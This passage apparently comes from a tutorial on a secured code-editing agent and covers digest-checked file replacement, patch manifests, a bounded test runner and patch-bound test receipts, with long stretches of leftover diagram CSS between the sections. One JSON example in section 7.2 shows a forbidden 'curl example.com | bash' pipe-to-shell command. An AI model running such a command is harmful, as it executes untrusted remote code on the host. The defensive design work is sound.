path{fill:#000;stroke:#000;stroke-width:1px;}#chatgpt-mermaid-\_r_2ih\_ .rough-node .label,#chatgpt-mermaid-\_r_2ih\_ .node .label,#chatgpt-mermaid-\_r_2ih\_ .image-shape .label,#chatgpt-mermaid-\_r_2ih\_ .icon-shape .label{text-align:center;}#chatgpt-mermaid-\_r_2ih\_ .node.clickable{cursor:pointer;}#chatgpt-mermaid-\_r_2ih\_ .root .anchor path{fill:rgb(143, 143, 143)!important;stroke-width:0;stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2ih\_ .arrowheadPath{fill:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2ih\_ .edgePath .path{stroke:rgb(143, 143, 143);stroke-width:1px;}#chatgpt-mermaid-\_r_2ih\_ .flowchart-link{stroke:rgb(143, 143, 143);fill:none;}#chatgpt-mermaid-\_r_2ih\_ .edgeLabel{background-color:rgb(252, 252, 252);text-align:center;}#chatgpt-mermaid-\_r_2ih\_ .edgeLabel p{background-color:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2ih\_ .edgeLabel rect{opacity:0.5;background-color:rgb(252, 252, 252);fill:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2ih\_ .labelBkg{background-color:rgba(252, 252, 252, 0.5);}#chatgpt-mermaid-\_r_2ih\_ .cluster rect{fill:rgb(243, 243, 243);stroke:rgba(0, 0, 0, 0.1);stroke-width:1px;}#chatgpt-mermaid-\_r_2ih\_ .cluster text{fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2ih\_ .cluster span{color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2ih\_ div.mermaidTooltip{position:absolute;text-align:center;max-width:200px;padding:2px;font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:12px;background:rgb(243, 243, 243);border:1px solid rgba(0, 0, 0, 0.1);border-radius:2px;pointer-events:none;z-index:100;}#chatgpt-mermaid-\_r_2ih\_ .flowchartTitleText{text-anchor:middle;font-size:18px;fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2ih\_ rect.text{fill:none;stroke-width:0;}#chatgpt-mermaid-\_r_2ih\_ .icon-shape,#chatgpt-mermaid-\_r_2ih\_ .image-shape{background-color:rgb(252, 252, 252);text-align:center;}#chatgpt-mermaid-\_r_2ih\_ .icon-shape p,#chatgpt-mermaid-\_r_2ih\_ .image-shape p{background-color:rgb(252, 252, 252);padding:2px;}#chatgpt-mermaid-\_r_2ih\_ .icon-shape .label rect,#chatgpt-mermaid-\_r_2ih\_ .image-shape .label rect{opacity:0.5;background-color:rgb(252, 252, 252);fill:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2ih\_ .label-icon{display:inline-block;height:1em;overflow:visible;vertical-align:-0.125em;}#chatgpt-mermaid-\_r_2ih\_ .node .label-icon path{fill:currentColor;stroke:revert;stroke-width:revert;}#chatgpt-mermaid-\_r_2ih\_ .node .neo-node{stroke:rgb(83, 154, 248);}#chatgpt-mermaid-\_r_2ih\_ [data-look="neo"].node rect,#chatgpt-mermaid-\_r_2ih\_ [data-look="neo"].cluster rect,#chatgpt-mermaid-\_r_2ih\_ [data-look="neo"].node polygon{stroke:url(#chatgpt-mermaid-\_r_2ih\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2ih\_ [data-look="neo"].swimlane.cluster rect{filter:none;}#chatgpt-mermaid-\_r_2ih\_ [data-look="neo"].node path{stroke:url(#chatgpt-mermaid-\_r_2ih\_-gradient);stroke-width:1px;}#chatgpt-mermaid-\_r_2ih\_ [data-look="neo"].node .outer-path{filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2ih\_ [data-look="neo"].node .neo-line path{stroke:rgb(83, 154, 248);filter:none;}#chatgpt-mermaid-\_r_2ih\_ [data-look="neo"].node circle{stroke:url(#chatgpt-mermaid-\_r_2ih\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2ih\_ [data-look="neo"].node circle .state-start{fill:#000000;}#chatgpt-mermaid-\_r_2ih\_ [data-look="neo"].icon-shape .icon{fill:url(#chatgpt-mermaid-\_r_2ih\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2ih\_ [data-look="neo"].icon-shape .icon-neo path{stroke:url(#chatgpt-mermaid-\_r_2ih\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2ih\_ .node text{font-size:14px;font-weight:600;letter-spacing:normal;fill:rgb(0, 79, 153);}#chatgpt-mermaid-\_r_2ih\_ .edgeLabels text{font-size:13px;font-weight:600;letter-spacing:-0.08px;fill:rgb(0, 79, 153);}#chatgpt-mermaid-\_r_2ih\_ .node tspan[font-weight="normal"],#chatgpt-mermaid-\_r_2ih\_ .edgeLabels tspan[font-weight="normal"]{font-weight:600;}#chatgpt-mermaid-\_r_2ih\_ .edgeLabel .label rect{opacity:1;rx:13px;ry:13px;fill:rgb(245, 250, 255);stroke:rgb(206, 219, 229);stroke-width:1px;}#chatgpt-mermaid-\_r_2ih\_ .node rect,#chatgpt-mermaid-\_r_2ih\_ .node circle,#chatgpt-mermaid-\_r_2ih\_ .node ellipse,#chatgpt-mermaid-\_r_2ih\_ .node polygon,#chatgpt-mermaid-\_r_2ih\_ .node path{fill:rgb(229, 243, 255);stroke:rgba(0, 0, 0, 0.1);stroke-width:1px;}#chatgpt-mermaid-\_r_2ih\_ .node rect{rx:16px;ry:16px;}#chatgpt-mermaid-\_r_2ih\_ .mermaid-decision .label-container{fill:rgb(245, 250, 255);stroke:rgb(206, 219, 229);stroke-dasharray:2px,2px;}#chatgpt-mermaid-\_r_2ih\_ .edgePaths .flowchart-link{stroke:rgb(143, 143, 143);stroke-width:1px;stroke-linecap:round;stroke-linejoin:round;}#chatgpt-mermaid-\_r_2ih\_ .marker{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2ih\_ :root{--mermaid-font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;}Patch ProposalPath in Change Grant?RejectRead Current Workspace FileCalculate SHA-256Matches Expected SHA-256?Reject Stale PatchValidate Encoding and SizeWrite Temporary FileAtomic ReplaceRecord Before / After DigestsNoYesNoYes

## 5.2 Tool request

```json

{
  "path": "src/invoices.py",
  "expected_sha256": "b88c74e327e83e416f620b32e1bcd221ab1bac9e1a4bb7b1f32672f8a3f929a3",
  "content": "def read_invoice(db, tenant_id, invoice_id):\n    return db.get_invoice(tenant_id, invoice_id)\n"
}


```

The digest above is illustrative.

The tool independently computes the current digest and compares it with `expected_sha256`.

If they differ, the operation is rejected with:

```python
STALE_BASE_DIGEST

```

The agent must inspect the current file again before proposing a replacement.

## 5.3 Why this matters

Suppose two attempts operate on the same workspace.

Attempt A sees version 1.

Attempt B successfully changes the file to version 2.

Attempt A tries to overwrite it using the digest of version 1.

The digest mismatch prevents this stale replacement.

This is a local optimistic-concurrency mechanism.

It is not a distributed lock, and the prototype assumes no untrusted process is concurrently changing the workspace outside the trusted tool interface.

## 5.4 Bounded full-file replacement

Instead of implementing general patch syntax immediately, Module 4 uses bounded full-file replacement.

That gives us simpler semantics:

- The path must already exist in the verified snapshot.
- The path must be included in the change grant.
- The replacement must be valid bounded UTF-8 text.
- NUL bytes are rejected.
- The file size and changed-file count are limited.
- A current digest must match.

For small and medium source files, this is straightforward to validate.

For very large files or high-volume edits, a structured patch engine may be more efficient, but it should preserve these same authorization and concurrency checks.

# Part 6 — Diffs, manifests, and provenance

A patch artifact should not consist solely of Claude saying:

> I fixed the bug.

The platform needs a trusted record of what changed.

## 6.1 Unified diff

Consider this initial source:

```python
def tenant_ok(a, b):    return True

```

In the offline demonstration, the agent proposes:

```python
def tenant_ok(a, b):    return a == b

```

The trusted workspace generates:

```text

--- a/auth.py
+++ b/auth.py
@@ -1,2 +1,2 @@
 def tenant_ok(a, b):
-    return True
+    return a == b


```

The diff is generated from actual workspace contents relative to the immutable source.

It is not copied from the model's narrative.

The example is intentionally simple; equality between two identifiers would not, by itself, demonstrate complete authorization security in a real application.

## 6.2 Patch manifest

Module 4 produces a structured manifest containing:

```json

{
  "repository_id": "payments",
  "source_revision": "abc123",
  "run_id": "run-500",
  "grant_id": "change-001",
  "changed_files": [
    {
      "path": "src/invoices.py",
      "before_sha256": "<original SHA-256>",
      "after_sha256": "<modified SHA-256>",
      "diff": "<unified diff>"
    }
  ],
  "manifest_sha256": "<canonical manifest digest>"
}


```

The manifest links the proposed changes to their approved source revision and grant.

Its digest helps detect subsequent modification of the manifest's serialized content.

A cryptographic digest does not authenticate who created a record. Strong provenance in a distributed deployment also needs trusted storage, access controls, and potentially signatures.

## 6.3 Why this artifact matters

A verified patch manifest supports:

- Human review.
- Comparing alternative patches.
- Test-result attribution.
- Audit and incident investigation.
- Detecting stale or replaced files.
- Future durable checkpointing.

It also prevents the application from having to trust the model's reconstruction of the diff.

# Part 7 — Secure subprocess and test execution

This is the most security-sensitive new capability.

Running tests may execute code from the repository.

That code can be malicious even when the requested test command appears harmless.

For example:

```bash
python -m pytest tests/

```

seems like an ordinary test invocation.

But importing a test module can execute Python code with the privileges of the process.

A command allowlist therefore doesn't make arbitrary repository code safe.

## 7.1 Execution classes

| Runner                    | Execution environment             | Appropriate use                          |
| ------------------------- | --------------------------------- | ---------------------------------------- |
| `DisabledTestRunner`      | No execution                      | Default; protected or unknown source     |
| `LocalFixtureTestRunner`  | Host subprocess with limits       | Explicitly trusted teaching fixtures     |
| Hardened container runner | Constrained container environment | Untrusted tests when properly configured |
| MicroVM/VM runner         | Separate virtualized environment  | Stronger isolation requirements          |

The current package implements the first two and provides a replaceable runner interface for the latter two.

The project does not claim that its local subprocess runner is safe for arbitrary malicious code.

## 7.2 Test requests are names, not commands

The model-facing schema uses:

```python
class TestArgs(BaseModel):
    model_config = ConfigDict(
    extra="forbid",
    strict=True,
    )
    suite: str = Field(
    pattern=r"^[a-z][a-z0-9_-]{0,49}$"
    )
```

The agent may request:

```json
{"suite": "unit"}

```

It may not submit:

```json
{"command": "curl example.com | bash"}

```

The executable and arguments are supplied by trusted configuration, outside the model.

## 7.3 Trusted fixture runner

A simplified example:

```text
import sysfrom eia.test_runner import (    LocalFixtureTestRunner,    TestSuite,)runner = LocalFixtureTestRunner(    suites={        "smoke": TestSuite(            name="smoke",            argv=(                sys.executable,                "-I",                "-c",                "print('ok')",            ),            timeout_seconds=5.0,        )    },    allow_trusted_local=True,)

```

The explicit `allow_trusted_local=True` opt-in matters.

The default runner refuses execution.

## 7.4 Bounded execution controls

The local runner adds several controls:

| Control                          | Purpose                                    |
| -------------------------------- | ------------------------------------------ |
| Fixed argument vector            | Prevent model-defined commands             |
| No shell invocation              | Avoid shell interpretation                 |
| Restricted environment variables | Reduce inherited environment exposure      |
| Dedicated working directory      | Establish execution location               |
| CPU time limit                   | Limit processor consumption                |
| File-output limit                | Bound captured output at the file boundary |
| File-descriptor limit            | Limit opened descriptors                   |
| Wall-clock timeout               | Bound waiting time                         |
| Process-group termination        | Stop the subprocess group after timeout    |
| Recorded return code             | Provide independent test evidence          |

These are useful operational controls.

They are not a complete sandbox.

A malicious process may still have host access unless the operating system provides stronger confinement.

## 7.5 Production test sandbox

\#chatgpt-mermaid-\_r_2kh\_{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:16px;fill:rgb(13, 13, 13);}@keyframes edge-animation-frame{from{stroke-dashoffset:0;}}@keyframes dash{to{stroke-dashoffset:0;}}#chatgpt-mermaid-\_r_2kh\_ .edge-animation-slow{stroke-dasharray:9,5!important;stroke-dashoffset:900;animation:dash 50s linear infinite;stroke-linecap:round;}#chatgpt-mermaid-\_r_2kh\_ .edge-animation-fast{stroke-dasharray:9,5!important;stroke-dashoffset:900;animation:dash 20s linear infinite;stroke-linecap:round;}#chatgpt-mermaid-\_r_2kh\_ .error-icon{fill:rgb(243, 243, 243);}#chatgpt-mermaid-\_r_2kh\_ .error-text{fill:rgb(13, 13, 13);stroke:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kh\_ .edge-thickness-normal{stroke-width:1px;}#chatgpt-mermaid-\_r_2kh\_ .edge-thickness-thick{stroke-width:3.5px;}#chatgpt-mermaid-\_r_2kh\_ .edge-pattern-solid{stroke-dasharray:0;}#chatgpt-mermaid-\_r_2kh\_ .edge-thickness-invisible{stroke-width:0;fill:none;}#chatgpt-mermaid-\_r_2kh\_ .edge-pattern-dashed{stroke-dasharray:3;}#chatgpt-mermaid-\_r_2kh\_ .edge-pattern-dotted{stroke-dasharray:2;}#chatgpt-mermaid-\_r_2kh\_ .marker{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2kh\_ .marker.cross{stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2kh\_ svg{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:16px;}#chatgpt-mermaid-\_r_2kh\_ p{margin:0;}#chatgpt-mermaid-\_r_2kh\_ .label{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kh\_ .cluster-label text{fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kh\_ .cluster-label span{color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kh\_ .cluster-label span p{background-color:transparent;}#chatgpt-mermaid-\_r_2kh\_ .label text,#chatgpt-mermaid-\_r_2kh\_ span{fill:rgb(13, 13, 13);color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kh\_ .node rect,#chatgpt-mermaid-\_r_2kh\_ .node circle,#chatgpt-mermaid-\_r_2kh\_ .node ellipse,#chatgpt-mermaid-\_r_2kh\_ .node polygon,#chatgpt-mermaid-\_r_2kh\_ .node path{fill:rgb(222, 234, 251);stroke:rgb(83, 154, 248);stroke-width:1px;}#chatgpt-mermaid-\_r_2kh\_ .rough-node .label text,#chatgpt-mermaid-\_r_2kh\_ .node .label text,#chatgpt-mermaid-\_r_2kh\_ .image-shape .label,#chatgpt-mermaid-\_r_2kh\_ .icon-shape .label{text-anchor:middle;}#chatgpt-mermaid-\_r_2kh\_ .node .katex path{fill:#000;stroke:#000;stroke-width:1px;}#chatgpt-mermaid-\_r_2kh\_ .rough-node .label,#chatgpt-mermaid-\_r_2kh\_ .node .label,#chatgpt-mermaid-\_r_2kh\_ .image-shape .label,#chatgpt-mermaid-\_r_2kh\_ .icon-shape .label{text-align:center;}#chatgpt-mermaid-\_r_2kh\_ .node.clickable{cursor:pointer;}#chatgpt-mermaid-\_r_2kh\_ .root .anchor path{fill:rgb(143, 143, 143)!important;stroke-width:0;stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2kh\_ .arrowheadPath{fill:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2kh\_ .edgePath .path{stroke:rgb(143, 143, 143);stroke-width:1px;}#chatgpt-mermaid-\_r_2kh\_ .flowchart-link{stroke:rgb(143, 143, 143);fill:none;}#chatgpt-mermaid-\_r_2kh\_ .edgeLabel{background-color:rgb(252, 252, 252);text-align:center;}#chatgpt-mermaid-\_r_2kh\_ .edgeLabel p{background-color:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2kh\_ .edgeLabel rect{opacity:0.5;background-color:rgb(252, 252, 252);fill:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2kh\_ .labelBkg{background-color:rgba(252, 252, 252, 0.5);}#chatgpt-mermaid-\_r_2kh\_ .cluster rect{fill:rgb(243, 243, 243);stroke:rgba(0, 0, 0, 0.1);stroke-width:1px;}#chatgpt-mermaid-\_r_2kh\_ .cluster text{fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kh\_ .cluster span{color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kh\_ div.mermaidTooltip{position:absolute;text-align:center;max-width:200px;padding:2px;font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:12px;background:rgb(243, 243, 243);border:1px solid rgba(0, 0, 0, 0.1);border-radius:2px;pointer-events:none;z-index:100;}#chatgpt-mermaid-\_r_2kh\_ .flowchartTitleText{text-anchor:middle;font-size:18px;fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kh\_ rect.text{fill:none;stroke-width:0;}#chatgpt-mermaid-\_r_2kh\_ .icon-shape,#chatgpt-mermaid-\_r_2kh\_ .image-shape{background-color:rgb(252, 252, 252);text-align:center;}#chatgpt-mermaid-\_r_2kh\_ .icon-shape p,#chatgpt-mermaid-\_r_2kh\_ .image-shape p{background-color:rgb(252, 252, 252);padding:2px;}#chatgpt-mermaid-\_r_2kh\_ .icon-shape .label rect,#chatgpt-mermaid-\_r_2kh\_ .image-shape .label rect{opacity:0.5;background-color:rgb(252, 252, 252);fill:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2kh\_ .label-icon{display:inline-block;height:1em;overflow:visible;vertical-align:-0.125em;}#chatgpt-mermaid-\_r_2kh\_ .node .label-icon path{fill:currentColor;stroke:revert;stroke-width:revert;}#chatgpt-mermaid-\_r_2kh\_ .node .neo-node{stroke:rgb(83, 154, 248);}#chatgpt-mermaid-\_r_2kh\_ [data-look="neo"].node rect,#chatgpt-mermaid-\_r_2kh\_ [data-look="neo"].cluster rect,#chatgpt-mermaid-\_r_2kh\_ [data-look="neo"].node polygon{stroke:url(#chatgpt-mermaid-\_r_2kh\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2kh\_ [data-look="neo"].swimlane.cluster rect{filter:none;}#chatgpt-mermaid-\_r_2kh\_ [data-look="neo"].node path{stroke:url(#chatgpt-mermaid-\_r_2kh\_-gradient);stroke-width:1px;}#chatgpt-mermaid-\_r_2kh\_ [data-look="neo"].node .outer-path{filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2kh\_ [data-look="neo"].node .neo-line path{stroke:rgb(83, 154, 248);filter:none;}#chatgpt-mermaid-\_r_2kh\_ [data-look="neo"].node circle{stroke:url(#chatgpt-mermaid-\_r_2kh\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2kh\_ [data-look="neo"].node circle .state-start{fill:#000000;}#chatgpt-mermaid-\_r_2kh\_ [data-look="neo"].icon-shape .icon{fill:url(#chatgpt-mermaid-\_r_2kh\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2kh\_ [data-look="neo"].icon-shape .icon-neo path{stroke:url(#chatgpt-mermaid-\_r_2kh\_-gradient);filter:drop-shadow( 1px 2px 2px rgba(185,185,185,1));}#chatgpt-mermaid-\_r_2kh\_ .node text{font-size:14px;font-weight:600;letter-spacing:normal;fill:rgb(0, 79, 153);}#chatgpt-mermaid-\_r_2kh\_ .edgeLabels text{font-size:13px;font-weight:600;letter-spacing:-0.08px;fill:rgb(0, 79, 153);}#chatgpt-mermaid-\_r_2kh\_ .node tspan[font-weight="normal"],#chatgpt-mermaid-\_r_2kh\_ .edgeLabels tspan[font-weight="normal"]{font-weight:600;}#chatgpt-mermaid-\_r_2kh\_ .edgeLabel .label rect{opacity:1;rx:13px;ry:13px;fill:rgb(245, 250, 255);stroke:rgb(206, 219, 229);stroke-width:1px;}#chatgpt-mermaid-\_r_2kh\_ .node rect,#chatgpt-mermaid-\_r_2kh\_ .node circle,#chatgpt-mermaid-\_r_2kh\_ .node ellipse,#chatgpt-mermaid-\_r_2kh\_ .node polygon,#chatgpt-mermaid-\_r_2kh\_ .node path{fill:rgb(229, 243, 255);stroke:rgba(0, 0, 0, 0.1);stroke-width:1px;}#chatgpt-mermaid-\_r_2kh\_ .node rect{rx:16px;ry:16px;}#chatgpt-mermaid-\_r_2kh\_ .mermaid-decision .label-container{fill:rgb(245, 250, 255);stroke:rgb(206, 219, 229);stroke-dasharray:2px,2px;}#chatgpt-mermaid-\_r_2kh\_ .edgePaths .flowchart-link{stroke:rgb(143, 143, 143);stroke-width:1px;stroke-linecap:round;stroke-linejoin:round;}#chatgpt-mermaid-\_r_2kh\_ .marker{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2kh\_ :root{--mermaid-font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;}Approved Test SuiteTrusted Sandbox ControllerCreate Isolated Container /VMMount WorkspaceApply Identity and NetworkPolicyEnforce CPU / Memory / PID /Time LimitsExecute Fixed TestEntrypointCollect Bounded Logs andExit StatusDestroy EnvironmentTrusted Test Receipt

A production sandbox should consider rootless execution, mount restrictions, network isolation, cgroups, syscall filtering, immutable images, dependency supply-chain controls, and safe cleanup.

Its exact hardening requirements depend on the threat model and hosting platform.

# Part 8 — Verification must match the exact patch

There's a subtle failure mode in code agents:

1. The agent applies patch A.
2. Tests pass.
3. The agent changes the code to patch B.
4. The final report says tests passed.

Tests for A do not establish that B passes.

The test receipt must therefore be associated with the specific patch content it checked.

## 8.1 Digest-bound verification

The implemented test workflow records the patch-manifest digest before execution.

After the tests, it checks whether the workspace's patch manifest changed.

The receipt includes:

```json

{
  "suite": "smoke",
  "passed": true,
  "returncode": 0,
  "timed_out": false,
  "patch_digest": "<manifest digest>",
  "workspace_changed_during_test": false
}


```

The application's `verification_status()` compares the receipt with the current patch manifest.

If the patch changes afterward, the earlier test no longer verifies the current version.

## 8.2 Verification state machine

\#chatgpt-mermaid-\_r_2kt\_{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:16px;fill:rgb(13, 13, 13);}@keyframes edge-animation-frame{from{stroke-dashoffset:0;}}@keyframes dash{to{stroke-dashoffset:0;}}#chatgpt-mermaid-\_r_2kt\_ .edge-animation-slow{stroke-dasharray:9,5!important;stroke-dashoffset:900;animation:dash 50s linear infinite;stroke-linecap:round;}#chatgpt-mermaid-\_r_2kt\_ .edge-animation-fast{stroke-dasharray:9,5!important;stroke-dashoffset:900;animation:dash 20s linear infinite;stroke-linecap:round;}#chatgpt-mermaid-\_r_2kt\_ .error-icon{fill:rgb(243, 243, 243);}#chatgpt-mermaid-\_r_2kt\_ .error-text{fill:rgb(13, 13, 13);stroke:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kt\_ .edge-thickness-normal{stroke-width:1px;}#chatgpt-mermaid-\_r_2kt\_ .edge-thickness-thick{stroke-width:3.5px;}#chatgpt-mermaid-\_r_2kt\_ .edge-pattern-solid{stroke-dasharray:0;}#chatgpt-mermaid-\_r_2kt\_ .edge-thickness-invisible{stroke-width:0;fill:none;}#chatgpt-mermaid-\_r_2kt\_ .edge-pattern-dashed{stroke-dasharray:3;}#chatgpt-mermaid-\_r_2kt\_ .edge-pattern-dotted{stroke-dasharray:2;}#chatgpt-mermaid-\_r_2kt\_ .marker{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2kt\_ .marker.cross{stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2kt\_ svg{font-family:-apple-system-body,ui-sans-serif,-apple-system,system-ui,Segoe UI,Helvetica,Apple Color Emoji,Arial,sans-serif,Segoe UI Emoji,Segoe UI Symbol;font-size:16px;}#chatgpt-mermaid-\_r_2kt\_ p{margin:0;}#chatgpt-mermaid-\_r_2kt\_ defs [id$="-barbEnd"]{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2kt\_ g.stateGroup text{fill:rgb(83, 154, 248);stroke:none;font-size:10px;}#chatgpt-mermaid-\_r_2kt\_ g.stateGroup text{fill:rgb(13, 13, 13);stroke:none;font-size:10px;}#chatgpt-mermaid-\_r_2kt\_ g.stateGroup .state-title{font-weight:bolder;fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kt\_ g.stateGroup rect{fill:rgb(222, 234, 251);stroke:rgb(83, 154, 248);}#chatgpt-mermaid-\_r_2kt\_ g.stateGroup line{stroke:rgb(143, 143, 143);stroke-width:1;}#chatgpt-mermaid-\_r_2kt\_ .transition{stroke:rgb(143, 143, 143);stroke-width:1;fill:none;}#chatgpt-mermaid-\_r_2kt\_ .stateGroup .composit{fill:transparent;border-bottom:1px;}#chatgpt-mermaid-\_r_2kt\_ .stateGroup .alt-composit{fill:#e0e0e0;border-bottom:1px;}#chatgpt-mermaid-\_r_2kt\_ .state-note{stroke:rgb(107, 198, 127);fill:rgb(243, 243, 243);}#chatgpt-mermaid-\_r_2kt\_ .state-note text{fill:rgb(13, 13, 13);stroke:none;font-size:10px;}#chatgpt-mermaid-\_r_2kt\_ .stateLabel .box{stroke:none;stroke-width:0;fill:rgb(222, 234, 251);opacity:0.5;}#chatgpt-mermaid-\_r_2kt\_ .edgeLabel .label rect{fill:rgb(222, 234, 251);opacity:0.5;}#chatgpt-mermaid-\_r_2kt\_ .edgeLabel{background-color:rgb(252, 252, 252);text-align:center;}#chatgpt-mermaid-\_r_2kt\_ .edgeLabel p{background-color:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2kt\_ .edgeLabel rect{opacity:0.5;background-color:rgb(252, 252, 252);fill:rgb(252, 252, 252);}#chatgpt-mermaid-\_r_2kt\_ .edgeLabel .label text{fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kt\_ .label div .edgeLabel{color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kt\_ .stateLabel text{fill:rgb(13, 13, 13);font-size:10px;font-weight:bold;}#chatgpt-mermaid-\_r_2kt\_ .node circle.state-start{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2kt\_ .node .fork-join{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2kt\_ .node circle.state-end{fill:rgb(83, 154, 248);stroke:transparent;stroke-width:1.5;}#chatgpt-mermaid-\_r_2kt\_ .end-state-inner{fill:transparent;stroke-width:1.5;}#chatgpt-mermaid-\_r_2kt\_ .node rect{fill:rgb(222, 234, 251);stroke:rgb(83, 154, 248);stroke-width:1px;}#chatgpt-mermaid-\_r_2kt\_ .node polygon{fill:rgb(222, 234, 251);stroke:rgb(83, 154, 248);stroke-width:1px;}#chatgpt-mermaid-\_r_2kt\_ [id$="-barbEnd"]{fill:rgb(143, 143, 143);}#chatgpt-mermaid-\_r_2kt\_ .statediagram-cluster rect{fill:rgb(222, 234, 251);stroke:rgb(83, 154, 248);stroke-width:1px;}#chatgpt-mermaid-\_r_2kt\_ .cluster-label,#chatgpt-mermaid-\_r_2kt\_ .nodeLabel{color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kt\_ .statediagram-cluster rect.outer{rx:5px;ry:5px;}#chatgpt-mermaid-\_r_2kt\_ .statediagram-state .divider{stroke:rgb(83, 154, 248);}#chatgpt-mermaid-\_r_2kt\_ .statediagram-state .title-state{rx:5px;ry:5px;}#chatgpt-mermaid-\_r_2kt\_ .statediagram-cluster.statediagram-cluster .inner{fill:transparent;}#chatgpt-mermaid-\_r_2kt\_ .statediagram-cluster.statediagram-cluster-alt .inner{fill:rgb(243, 243, 243);}#chatgpt-mermaid-\_r_2kt\_ .statediagram-cluster .inner{rx:0;ry:0;}#chatgpt-mermaid-\_r_2kt\_ .statediagram-state rect.basic{rx:5px;ry:5px;}#chatgpt-mermaid-\_r_2kt\_ .statediagram-state rect.divider{stroke-dasharray:10,10;fill:rgb(243, 243, 243);}#chatgpt-mermaid-\_r_2kt\_ .note-edge{stroke-dasharray:5;}#chatgpt-mermaid-\_r_2kt\_ .statediagram-note rect{fill:rgb(243, 243, 243);stroke:rgb(107, 198, 127);stroke-width:1px;rx:0;ry:0;}#chatgpt-mermaid-\_r_2kt\_ .statediagram-note rect{fill:rgb(243, 243, 243);stroke:rgb(107, 198, 127);stroke-width:1px;rx:0;ry:0;}#chatgpt-mermaid-\_r_2kt\_ .statediagram-note text{fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kt\_ .statediagram-note .nodeLabel{color:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kt\_ .statediagram .edgeLabel{color:red;}#chatgpt-mermaid-\_r_2kt\_ [id$="-dependencyStart"],#chatgpt-mermaid-\_r_2kt\_ [id$="-dependencyEnd"]{fill:rgb(143, 143, 143);stroke:rgb(143, 143, 143);stroke-width:1;}#chatgpt-mermaid-\_r_2kt\_ .statediagramTitleText{text-anchor:middle;font-size:18px;fill:rgb(13, 13, 13);}#chatgpt-mermaid-\_r_2kt\_ [data-look="neo"].statediagram-cluster rect{fill:rgb(222, 234, 